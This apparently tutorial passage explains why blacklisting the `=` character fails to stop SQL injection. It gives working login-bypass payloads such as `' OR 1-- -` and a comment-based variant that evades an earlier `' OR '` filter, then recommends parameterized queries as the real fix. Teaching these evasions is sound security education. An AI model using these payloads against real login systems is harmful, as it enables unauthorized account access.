The equals-sign check is again a blacklist of one syntactic pattern. SQL allows conditions to be made true without using `=` at all.

For example, if the server only checks for `=`, submit

```sql
' OR 1-- -
```

If the vulnerable query is

```sql
SELECT * FROM users
WHERE username = '<input>' AND password = '<password>';
```

then the input produces

```sql
SELECT * FROM users
WHERE username = '' OR 1-- -' AND password = '<password>';
```

The leading `'` closes the username string, `OR 1` is a true condition in SQL, and `-- -` comments out the remaining part of the original query, including the password check. The input contains no equals sign.

If the earlier `' OR '` filter is also still active, the attacker can combine both evasions by using comments instead of spaces:

```sql
'/**/OR/**/1-- -
```

This contains no literal `' OR '` and no `=`. It produces the effective condition

```sql
username = '' OR 1
```

which is true for all rows, bypassing the authentication check. The check for `=` therefore fails because SQL injection does not require the equals operator: truth can be expressed with constants such as `1`, with keywords such as `TRUE`, or with other operators such as `LIKE`, `BETWEEN`, or `IS NOT NULL`. The robust defense is not to blacklist characters but to use parameterized queries or prepared statements, so that input is always treated as data rather than SQL syntax.
